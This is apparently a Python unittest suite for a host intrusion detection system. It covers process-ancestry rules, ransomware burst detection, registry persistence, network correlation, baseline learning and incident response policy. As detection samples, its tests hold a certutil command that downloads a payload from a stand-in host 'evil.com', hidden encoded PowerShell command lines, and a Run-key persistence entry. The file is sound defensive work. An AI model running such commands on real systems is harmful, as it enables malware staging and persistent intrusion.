"""
Phase 3 Comprehensive Test Suite:
1. Standardized Behavior Events and Visibility Model (Process, Registry, FileActivity, Network, SensorHealth).
2. Process Ancestry & Suspicious Sequence Detection (Office->Script, Script->LOLBAS, Masquerading, Temp Exec).
3. Ransomware Burst Detection (Sliding-window velocity, encrypted extensions, cooldown).
4. Registry and Startup Persistence Detection.
5. Outbound Network Connection Correlation.
6. Baseline Learning, Multi-Dimensional Modeling, Poisoning Defense, and Anomaly Detection.
7. Incident Correlation, Multi-Source Corroboration Escalation, and Controlled Response Policy Engine.
8. End-to-End Phase 3 Pipeline Integration in HIDS.
"""

import collections
import copy
import json
import os
import shutil
import stat
import sys
import tempfile
import time
import unittest
from unittest.mock import MagicMock, patch

from finding import Finding, get_normalized_hostname, get_utc_iso_timestamp
from behavior_events import (
    BehaviorEvent,
    ProcessEvent,
    RegistryEvent,
    FileActivityEvent,
    NetworkEvent,
    SensorHealthTracker,
    is_private_or_loopback_ip,
    RANSOMWARE_SUSPICIOUS_EXTENSIONS,
)
from behavior_detectors import (
    ProcessAncestryDetector,
    RansomwareBurstDetector,
    PersistenceDetector,
    NetworkCorrelationDetector,
)
from baseline_manager import BaselineManager
from incident_correlator import (
    CorrelatedIncident,
    IncidentCorrelator,
    ResponsePolicyEngine,
    CRITICAL_SYSTEM_PROCESS_WHITELIST,
)
from internal_integrity import InternalIntegrityMonitor
from hids import HIDS


class TestStandardizedBehaviorEvents(unittest.TestCase):
    """Verify standardization, serialization, and explicit data availability tracking across events."""

    def test_process_event_serialization_and_data_availability(self):
        """ProcessEvent serializes with full ancestry and explicit availability tags."""
        event = ProcessEvent(
            pid=4242,
            name="powershell.exe",
            exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -NoProfile -ExecutionPolicy Bypass -Command ...",
            parent_pid=1234,
            parent_name="winword.exe",
            parent_command_line=r'"C:\Program Files\Microsoft Office\winword.exe" evil.docx',
            username="CORP\\testuser",
            sha256="0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
            data_availability={
                "process_name": "AVAILABLE",
                "process_path": "AVAILABLE",
                "parent_name": "AVAILABLE",
                "parent_command_line": "AVAILABLE",
                "sha256": "AVAILABLE",
                "signer": "UNAVAILABLE:NOT_CHECKED",
            },
        )
        self.assertEqual(event.name, "powershell.exe")
        self.assertEqual(event.parent_name, "winword.exe")
        self.assertEqual(event.data_availability["signer"], "UNAVAILABLE:NOT_CHECKED")

        d = event.to_dict()
        self.assertEqual(d["event_type"], "process_start")
        self.assertEqual(d["pid"], 4242)
        self.assertEqual(d["parent_pid"], 1234)
        self.assertIn("host", d)
        self.assertIn("timestamp", d)

    def test_process_event_from_pid_live(self):
        """from_pid extracts details safely from current running process."""
        health = SensorHealthTracker()
        event = ProcessEvent.from_pid(os.getpid(), sensor_health=health)
        self.assertIsNotNone(event)
        self.assertEqual(event.pid, os.getpid())
        self.assertTrue("python" in event.name.lower() or len(event.name) > 0)
        self.assertEqual(health.access_denied_counts.get("process_open", 0), 0)

    def test_process_event_access_denied_handling(self):
        """from_pid records access denials and returns explicit unavailable tags."""
        import psutil
        health = SensorHealthTracker()
        with patch("psutil.Process", side_effect=psutil.AccessDenied(pid=9999, name="protected.exe")):
            event = ProcessEvent.from_pid(9999, sensor_health=health)
            self.assertIsNotNone(event)
            self.assertEqual(event.pid, 9999)
            self.assertEqual(event.data_availability["process_access"], "UNAVAILABLE:ACCESS_DENIED")
            self.assertEqual(health.access_denied_counts.get("process_open", 0), 1)

    def test_process_event_socket_query_failure_handling(self):
        """When socket inspection raises RuntimeError (e.g. GetExtendedTcpTable failed), process event is preserved."""
        health = SensorHealthTracker()
        with patch("psutil.Process.net_connections", side_effect=RuntimeError("GetExtendedTcpTable failed")):
            event = ProcessEvent.from_pid(os.getpid(), sensor_health=health)
            self.assertIsNotNone(event)
            self.assertEqual(event.pid, os.getpid())
            self.assertEqual(event.active_connections, [])
            self.assertTrue(event.data_availability["connections"].startswith("UNAVAILABLE"))
            self.assertEqual(health.missed_events_counts.get("socket_inspection_failed", 0), 1)

    def test_registry_event_serialization(self):
        """RegistryEvent captures previous state, attribution, and action."""
        event = RegistryEvent(
            hive="HKCU",
            key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
            value_name="MaliciousUpdater",
            value_data=r"C:\Users\Public\update.exe",
            previous_data=None,
            action="value_created",
            pid=2048,
            process_name="cmd.exe",
        )
        d = event.to_dict()
        self.assertIn("registry", d["event_type"])
        self.assertEqual(d["action"], "value_created")
        self.assertEqual(d["value_name"], "MaliciousUpdater")
        self.assertEqual(d["pid"], 2048)

    def test_file_activity_event_ransomware_extension(self):
        """FileActivityEvent recognizes ransomware extensions."""
        ev1 = FileActivityEvent(r"C:\Data\finance.xlsx.locked", action="created")
        self.assertTrue(ev1.is_suspicious_extension)
        self.assertEqual(ev1.extension, ".locked")

        ev2 = FileActivityEvent(r"C:\Data\notes.txt", action="modified")
        self.assertFalse(ev2.is_suspicious_extension)

    def test_network_event_loopback_and_outbound(self):
        """NetworkEvent classifies public IPs as outbound and ignores private/loopback."""
        ev_local = NetworkEvent(
            pid=100, local_ip="127.0.0.1", local_port=5000,
            remote_ip="127.0.0.1", remote_port=5001
        )
        self.assertFalse(ev_local.is_outbound)

        ev_private = NetworkEvent(
            pid=100, local_ip="192.168.1.50", local_port=49152,
            remote_ip="192.168.1.1", remote_port=53
        )
        self.assertFalse(ev_private.is_outbound)

        ev_public = NetworkEvent(
            pid=100, local_ip="192.168.1.50", local_port=49153,
            remote_ip="198.51.100.45", remote_port=443, process_name="powershell.exe"
        )
        self.assertTrue(ev_public.is_outbound)

    def test_sensor_health_tracker_degradation(self):
        """SensorHealthTracker records gaps and flags status as DEGRADED if thresholds exceed."""
        tracker = SensorHealthTracker()
        self.assertEqual(tracker.get_health_status()["status"], "HEALTHY")

        for _ in range(55):
            tracker.record_access_denied("process_open")

        status = tracker.get_health_status()
        self.assertEqual(status["status"], "DEGRADED")
        self.assertEqual(status["total_access_denials"], 55)
        self.assertIn("visibility_limitations_note", status)


class TestProcessAncestryDetector(unittest.TestCase):
    """Verify behavioral ancestry detection rules and evidence attachment."""

    def setUp(self):
        self.detector = ProcessAncestryDetector()

    def test_office_launching_script_detection(self):
        """Word launching PowerShell with hidden execution triggers Critical finding."""
        event = ProcessEvent(
            pid=3000,
            name="powershell.exe",
            exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -w hidden -enc aQBlAHgA...",
            parent_pid=1500,
            parent_name="winword.exe",
            parent_command_line=r'"C:\Program Files\Microsoft Office\winword.exe" report.docm',
        )
        findings = self.detector.analyze(event)
        self.assertTrue(len(findings) >= 1)
        f = findings[0]
        self.assertEqual(f.source, "behavior")
        self.assertEqual(f.severity, "Critical")
        self.assertTrue(f.confidence >= 0.90)
        self.assertIn("winword.exe -> powershell.exe", f.evidence["sequence"])
        self.assertIn("Office/Document reader launched script interpreter", f.message)

    def test_script_launching_lolbas_utility(self):
        """PowerShell chaining into certutil downloader triggers alert."""
        event = ProcessEvent(
            pid=4000,
            name="certutil.exe",
            exe_path=r"C:\Windows\System32\certutil.exe",
            command_line="certutil.exe -urlcache -split -f http://evil.com/payload.exe payload.exe",
            parent_pid=3000,
            parent_name="powershell.exe",
        )
        findings = self.detector.analyze(event)
        self.assertTrue(len(findings) >= 1)
        f = findings[0]
        self.assertEqual(f.severity, "Critical")
        self.assertIn("LOLBAS staging utility", f.message)
        self.assertIn("powershell.exe -> certutil.exe", f.evidence["sequence"])

    def test_masquerading_system_binary(self):
        """svchost.exe executing outside System32 triggers Critical binary masquerading."""
        event = ProcessEvent(
            pid=5000,
            name="svchost.exe",
            exe_path=r"C:\Users\Public\svchost.exe",
            command_line=r"C:\Users\Public\svchost.exe -k netsvcs",
            parent_pid=2000,
            parent_name="explorer.exe",
        )
        findings = self.detector.analyze(event)
        self.assertTrue(len(findings) >= 1)
        masq = next(f for f in findings if "masquerading" in f.rule_or_detector_version)
        self.assertEqual(masq.severity, "Critical")
        self.assertEqual(masq.confidence, 0.98)
        self.assertIn("non-system location", masq.message)

    def test_legitimate_system_binary_location_no_masquerading(self):
        """svchost.exe executing inside System32 does not trigger masquerading."""
        event = ProcessEvent(
            pid=600,
            name="svchost.exe",
            exe_path=r"C:\Windows\System32\svchost.exe",
            command_line=r"C:\Windows\System32\svchost.exe -k netsvcs",
            parent_pid=500,
            parent_name="services.exe",
        )
        findings = self.detector.analyze(event)
        self.assertEqual(len(findings), 0)

    def test_writable_directory_execution(self):
        """Executable launched from Temp directory via script parent triggers finding."""
        event = ProcessEvent(
            pid=5500,
            name="dropper_payload.exe",
            exe_path=r"C:\Users\Target\AppData\Local\Temp\dropper_payload.exe",
            command_line=r"C:\Users\Target\AppData\Local\Temp\dropper_payload.exe",
            parent_pid=4000,
            parent_name="powershell.exe",
        )
        findings = self.detector.analyze(event)
        self.assertTrue(len(findings) >= 1)
        f = findings[0]
        self.assertEqual(f.severity, "High")
        self.assertIn("temporary directory", f.message.lower())

    def test_benign_ancestry_no_false_positive(self):
        """Legitimate browser startup from Explorer triggers no behavioral alerts."""
        event = ProcessEvent(
            pid=6000,
            name="chrome.exe",
            exe_path=r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            command_line=r'"C:\Program Files\Google\Chrome\Application\chrome.exe"',
            parent_pid=1000,
            parent_name="explorer.exe",
        )
        findings = self.detector.analyze(event)
        self.assertEqual(len(findings), 0)


class TestRansomwareBurstDetector(unittest.TestCase):
    """Verify sliding-window burst detection, encrypted extensions, and cooldown behavior."""

    def setUp(self):
        self.detector = RansomwareBurstDetector(window_seconds=10.0, burst_count_threshold=15)

    def test_burst_detection_above_threshold(self):
        """Rapid generation of 16 file modification events triggers burst finding."""
        finding = None
        for i in range(16):
            ev = FileActivityEvent(
                file_path=rf"C:\Users\Target\Documents\doc_{i}.docx",
                action="modified",
                size_bytes=1024,
            )
            res = self.detector.record_activity(ev)
            if res:
                finding = res

        self.assertIsNotNone(finding)
        self.assertEqual(finding.source, "behavior")
        self.assertEqual(finding.severity, "High")
        self.assertIn("RANSOMWARE BURST DETECTED", finding.message)
        self.assertTrue(finding.evidence["events_in_window"] >= 15)

    def test_targeted_ransomware_extension_trigger(self):
        """Targeted ransomware extensions (.locked) trigger Critical finding even on low volume."""
        finding = None
        for i in range(4):
            ev = FileActivityEvent(
                file_path=rf"C:\Users\Target\Documents\file_{i}.pdf.locked",
                action="created",
                size_bytes=2048,
            )
            res = self.detector.record_activity(ev)
            if res:
                finding = res

        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, "Critical")
        self.assertEqual(finding.confidence, 0.95)
        self.assertIn(".locked", finding.evidence["encrypted_extensions"])

    def test_cooldown_prevents_duplicate_spam(self):
        """Subsequent events during cooldown window return None."""
        first_finding = None
        for i in range(16):
            ev = FileActivityEvent(rf"C:\Docs\f_{i}.txt", action="modified")
            res = self.detector.record_activity(ev)
            if res:
                first_finding = res

        self.assertIsNotNone(first_finding)

        # Immediate next event during cooldown should be suppressed
        ev_next = FileActivityEvent(r"C:\Docs\extra.txt", action="modified")
        res_next = self.detector.record_activity(ev_next)
        self.assertIsNone(res_next)


class TestPersistenceDetector(unittest.TestCase):
    """Verify detection of registry Run/RunOnce persistence entries and evasion flags."""

    def setUp(self):
        self.detector = PersistenceDetector()

    def test_registry_run_key_suspicious_script(self):
        """Run key with hidden PowerShell flags triggers High persistence finding."""
        event = RegistryEvent(
            hive="HKCU",
            key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
            value_name="SecurityUpdate",
            value_data=r"powershell.exe -w hidden -enc WwBTAHkAcwB0AGUAbQAuAE4AZQB0...",
            action="value_created",
            pid=1200,
            process_name="powershell.exe",
        )
        findings = self.detector.analyze(event)
        self.assertTrue(len(findings) >= 1)
        f = findings[0]
        self.assertEqual(f.source, "registry")
        self.assertIn(f.severity, ["High", "Critical"])
        self.assertIn("persistence", f.message.lower())
        self.assertIn("invokes script interpreter", f.evidence["indicators"])

    def test_registry_run_key_writable_target(self):
        """Run key pointing to AppData/Temp directory triggers alert."""
        event = RegistryEvent(
            hive="HKLM",
            key_path=r"Software\Microsoft\Windows\CurrentVersion\RunOnce",
            value_name="ChromeSetup",
            value_data=r"C:\Users\Public\Temp\chrome_setup.exe",
            action="value_created",
        )
        findings = self.detector.analyze(event)
        self.assertTrue(len(findings) >= 1)
        self.assertTrue(any("writable" in ind for ind in findings[0].evidence["indicators"]))

    def test_benign_autorun_no_high_alert(self):
        """Standard software autorun in Program Files does not trigger high-severity alert."""
        event = RegistryEvent(
            hive="HKLM",
            key_path=r"Software\Microsoft\Windows\CurrentVersion\Run",
            value_name="RealtekAudio",
            value_data=r'"C:\Program Files\Realtek\Audio\RtkAudUService64.exe" -auto',
            action="value_created",
        )
        findings = self.detector.analyze(event)
        self.assertEqual(len(findings), 0)


class TestNetworkCorrelationDetector(unittest.TestCase):
    """Verify correlation of outbound network connections from scripts and temporary paths."""

    def setUp(self):
        self.detector = NetworkCorrelationDetector()

    def test_script_initiating_external_c2(self):
        """PowerShell opening socket to external public IP triggers finding."""
        event = NetworkEvent(
            pid=4500,
            proto="TCP",
            local_ip="192.168.1.100",
            local_port=52000,
            remote_ip="203.0.113.15",
            remote_port=443,
            process_name="powershell.exe",
            process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        )
        finding = self.detector.analyze(event)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.source, "behavior")
        self.assertEqual(finding.severity, "High")
        self.assertIn("outbound connection", finding.message.lower())
        self.assertIn("powershell.exe -> 203.0.113.15:443", finding.evidence["connection"])

    def test_writable_dir_binary_initiating_external_socket(self):
        """Binary running in %TEMP% opening external connection triggers alert."""
        event = NetworkEvent(
            pid=4600,
            proto="TCP",
            local_ip="192.168.1.100",
            local_port=52001,
            remote_ip="198.51.100.99",
            remote_port=8080,
            process_name="agent.exe",
            process_path=r"C:\Users\Target\AppData\Local\Temp\agent.exe",
        )
        finding = self.detector.analyze(event)
        self.assertIsNotNone(finding)
        self.assertIn("temporary or user-writable path", finding.evidence["rationale"])

    def test_loopback_and_private_connections_ignored(self):
        """Connections to 127.0.0.1 and private IPs are ignored."""
        ev_loop = NetworkEvent(
            pid=4500, proto="TCP", local_ip="127.0.0.1", local_port=8080,
            remote_ip="127.0.0.1", remote_port=8080, process_name="powershell.exe"
        )
        self.assertIsNone(self.detector.analyze(ev_loop))


class TestBaselineManager(unittest.TestCase):
    """Verify multi-dimensional baseline learning, seal updates, poisoning defense, and anomaly detection."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.baseline_path = os.path.join(self.temp_dir, "test_baseline.json")
        self.seal_path = os.path.join(self.temp_dir, "test_seal.json")
        self.integrity_monitor = InternalIntegrityMonitor(seal_path=self.seal_path)
        self.manager = BaselineManager(
            baseline_path=self.baseline_path,
            integrity_monitor=self.integrity_monitor,
        )

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_learning_mode_and_provisioning(self):
        """Record observations during learning mode and persist authoritative baseline."""
        self.manager.start_learning()
        self.assertTrue(self.manager.is_learning)

        self.manager.record_process_observation(
            parent_name="services.exe",
            child_name="svchost.exe",
            exe_path=r"C:\Windows\System32\svchost.exe"
        )
        self.manager.record_process_observation(
            parent_name="explorer.exe",
            child_name="notepad.exe",
            exe_path=r"C:\Windows\System32\notepad.exe"
        )

        ok = self.manager.provision_baseline()
        self.assertTrue(ok)
        self.assertFalse(self.manager.is_learning)
        self.assertTrue(os.path.exists(self.baseline_path))

        # Reload and verify
        reloaded = BaselineManager(baseline_path=self.baseline_path)
        self.assertTrue(reloaded.load_baseline())
        self.assertIn("services.exe->svchost.exe", reloaded.process_ancestry)
        self.assertIn("explorer.exe->notepad.exe", reloaded.process_ancestry)
        self.assertIn("c:\\windows\\system32", reloaded.standard_exe_locations["svchost.exe"])

    def test_poisoning_defense_suppresses_learning_during_compromise(self):
        """Active alerts or compromise prevent recording observations into baseline."""
        self.manager.start_learning()

        # Suppressed sample
        self.manager.record_process_observation(
            parent_name="winword.exe",
            child_name="powershell.exe",
            exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            is_compromised_or_alert=True,
        )
        self.assertNotIn("winword.exe->powershell.exe", self.manager.process_ancestry)

    def test_anomaly_detection_on_unseen_ancestry_and_path(self):
        """Anomalous ancestry and path are detected once baseline is provisioned."""
        self.manager.start_learning()
        self.manager.record_process_observation(
            parent_name="services.exe",
            child_name="svchost.exe",
            exe_path=r"C:\Windows\System32\svchost.exe"
        )
        self.manager.provision_baseline()

        # 1. Normal observation -> 0 anomalies
        anomalies_norm = self.manager.check_process_anomalies(
            parent_name="services.exe",
            child_name="svchost.exe",
            exe_path=r"C:\Windows\System32\svchost.exe"
        )
        self.assertEqual(len(anomalies_norm), 0)

        # 2. Unseen ancestry pair
        anomalies_pair = self.manager.check_process_anomalies(
            parent_name="winword.exe",
            child_name="svchost.exe",
            exe_path=r"C:\Windows\System32\svchost.exe"
        )
        self.assertTrue(any("unseen process ancestry" in a for a in anomalies_pair))

        # 3. Anomalous directory for known process
        anomalies_dir = self.manager.check_process_anomalies(
            parent_name="services.exe",
            child_name="svchost.exe",
            exe_path=r"C:\Users\Public\svchost.exe"
        )
        self.assertTrue(any("anomalous executable path" in a for a in anomalies_dir))

    def test_reset_baseline(self):
        """reset_baseline clears existing models and re-enters learning mode."""
        self.manager.start_learning()
        self.manager.record_process_observation("explorer.exe", "calc.exe")
        self.manager.provision_baseline()
        self.assertEqual(len(self.manager.process_ancestry), 1)

        self.manager.reset_baseline()
        self.assertTrue(self.manager.is_learning)
        self.assertEqual(len(self.manager.process_ancestry), 0)


class TestIncidentCorrelationAndContainment(unittest.TestCase):
    """Verify multi-source corroboration escalation and controlled response policy containment."""

    def test_multi_source_corroboration_escalates_incident(self):
        """Correlating Process, Behavior, and Network findings escalates severity to Critical."""
        correlator = IncidentCorrelator(correlation_window_seconds=60.0)

        # 1. Initial process finding (Medium severity)
        f1 = Finding(
            source="process",
            message="Unusual process arguments",
            severity="Medium",
            confidence=0.70,
            pid=7777,
            process_name="powershell.exe",
            process_path=r"C:\Windows\System32\powershell.exe",
            risk_score=55,
        )
        inc, is_new1 = correlator.correlate(f1)
        self.assertTrue(is_new1)
        self.assertEqual(inc.severity, "Medium")

        # 2. Second finding: Office->Script ancestry behavior (High severity)
        f2 = Finding(
            source="behavior",
            message="Office launched script interpreter",
            severity="High",
            confidence=0.90,
            pid=7777,
            process_name="powershell.exe",
            process_path=r"C:\Windows\System32\powershell.exe",
            risk_score=80,
        )
        inc, is_new2 = correlator.correlate(f2)
        self.assertFalse(is_new2)
        # 2 independent sources -> escalated score and severity
        self.assertEqual(inc.severity, "High")
        self.assertTrue(inc.risk_score >= 95)

        # 3. Third finding: Outbound network connection to C2
        f3 = Finding(
            source="network",
            message="Outbound socket to external IP",
            severity="High",
            confidence=0.85,
            pid=7777,
            process_name="powershell.exe",
            risk_score=75,
        )
        inc, is_new3 = correlator.correlate(f3)
        self.assertFalse(is_new3)
        # 3 independent sources -> Critical severity
        self.assertEqual(inc.severity, "Critical")
        self.assertEqual(inc.risk_score, 100)
        self.assertEqual(len(inc.sources), 3)

    def test_response_policy_defaults_to_alert_only(self):
        """By default, ResponsePolicyEngine does not terminate processes."""
        policy = ResponsePolicyEngine(allow_kill_process=False)
        finding = Finding(
            source="behavior",
            message="Critical threat detected",
            severity="Critical",
            confidence=0.99,
            pid=8888,
            process_name="malware.exe",
        )
        decision, status, record = policy.evaluate_process_response(finding, "malware.exe", 8888)
        self.assertEqual(decision, "alert_only")
        self.assertEqual(status, "detected_only")
        self.assertIn("disabled by policy", record["rationale"])

    def test_response_policy_critical_system_protection(self):
        """Critical system processes cannot be terminated even under policy termination."""
        policy = ResponsePolicyEngine(allow_kill_process=True)
        for protected in ["svchost.exe", "explorer.exe", "services.exe", "winlogon.exe"]:
            finding = Finding(
                source="behavior",
                message=f"Suspicious activity on {protected}",
                severity="Critical",
                confidence=0.99,
                pid=999,
                process_name=protected,
            )
            decision, status, record = policy.evaluate_process_response(finding, protected, 999)
            self.assertEqual(decision, "alert_only")
            self.assertIn("Protected system critical process", record["rationale"])

    def test_response_policy_authorized_termination(self):
        """Non-whitelisted process meeting critical threshold qualifies for termination."""
        policy = ResponsePolicyEngine(allow_kill_process=True)
        finding = Finding(
            source="behavior",
            message="Critical ransomware stager",
            severity="Critical",
            confidence=0.95,
            pid=7777,
            process_name="dropper.exe",
        )
        decision, status, record = policy.evaluate_process_response(finding, "dropper.exe", 7777)
        self.assertEqual(decision, "terminate")
        self.assertEqual(status, "terminated")


class TestEndToEndPipelinePhase3(unittest.TestCase):
    """Verify integration of Phase 3 behavioral detection, burst tracking, and correlation in HIDS."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.test_area = os.path.join(self.temp_dir, "test_area")
        self.test_quarantine = os.path.join(self.temp_dir, "test_quarantine")
        os.makedirs(self.test_area, exist_ok=True)
        os.makedirs(self.test_quarantine, exist_ok=True)

        self.hids = HIDS()
        self.hids.quarantine_dir = self.test_quarantine
        self.hids.config.set("PATHS", "quarantine_dir", self.test_quarantine)

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_pipeline_ancestry_detection_and_ledger_recording(self):
        """Office -> PowerShell stager analyzed in HIDS generates behavioral finding and ledger record."""
        # Simulate analyze_process for Office -> PowerShell execution
        self.hids.analyze_process(
            name="powershell.exe",
            pid=9876,
            path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command_line="powershell.exe -w hidden -enc JAB3AGMA...",
            parent_pid=1234,
            parent_name="winword.exe",
        )
        activities = self.hids.suspicious_activities
        self.assertTrue(len(activities) > 0)
        latest: Finding = activities[-1]

        # Verify finding attributes
        self.assertIn(latest.severity, ["High", "Critical"])
        self.assertEqual(latest.pid, 9876)

        # Verify incident correlator tracking
        incidents = self.hids.incident_correlator.active_incidents
        self.assertTrue(len(incidents) > 0)

        # Verify audit ledger valid
        is_valid, errors = self.hids.audit_ledger.verify_integrity()
        self.assertTrue(is_valid, f"Ledger corrupted: {errors}")

    def test_pipeline_ransomware_burst_in_analyze_file(self):
        """Rapid file writes through analyze_file trigger burst detection and ledger append."""
        for i in range(16):
            p = os.path.join(self.test_area, f"doc_{i}.dat")
            with open(p, "wb") as f:
                f.write(b"data_" * 10)
            self.hids.analyze_file(p, "modified")

        activities = self.hids.suspicious_activities
        burst_finding = next((a for a in activities if "RANSOMWARE BURST DETECTED" in a.message), None)
        self.assertIsNotNone(burst_finding)
        self.assertEqual(burst_finding.source, "behavior")

        # Verify ledger audit append
        is_valid, errors = self.hids.audit_ledger.verify_integrity()
        self.assertTrue(is_valid, f"Ledger verification failed: {errors}")

    def test_pipeline_get_status_phase3_fields(self):
        """get_status provides sensor_health, baseline_status, and active_incidents."""
        status = self.hids.get_status()
        self.assertIn("sensor_health", status)
        self.assertEqual(status["sensor_health"]["status"], "HEALTHY")
        self.assertIn("baseline_status", status)
        self.assertIn("active_incidents", status)
        components = status["components"]
        self.assertIn("baseline_tracked_ancestry", components)
        self.assertIn("active_incident_count", components)


if __name__ == "__main__":
    unittest.main()
